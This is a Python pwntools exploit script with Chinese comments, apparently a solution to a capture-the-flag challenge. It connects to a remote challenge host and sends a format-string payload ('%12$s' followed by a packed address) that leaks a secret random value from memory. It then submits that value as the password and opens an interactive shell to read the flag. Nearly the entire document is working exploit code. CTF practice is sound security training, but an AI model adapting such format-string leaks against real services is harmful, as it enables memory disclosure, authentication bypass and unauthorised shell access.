from pwn import *

context.arch = 'i386'
context.log_level = 'debug'

secret = 0x0804c044

host = 'b56dfodrhm6htersmkssqloolm.env.ctf2.wetolink.com'
r = remote(host, 9997, ssl=True, sni=host)

# 实测：buf 起始 = 第 10 个参数，buf+8 = 第 12 个参数
payload = b'%12$s'.ljust(8, b'\0') + p32(secret)

r.sendlineafter(b'your name:', payload)

r.recvuntil(b'Hello,')
leak = r.recvuntil(b'your passwd:', drop=True)   # 随机数原始字节（0~4 字节）
value = u32(leak[:4].ljust(4, b'\0'))
if value >= 0x80000000:          # atoi 按有符号 int 比较
    value -= 0x100000000
log.success(f'random = {value}')

r.sendline(str(value).encode())
r.interactive()                  # ok!! → shell，进去 cat flag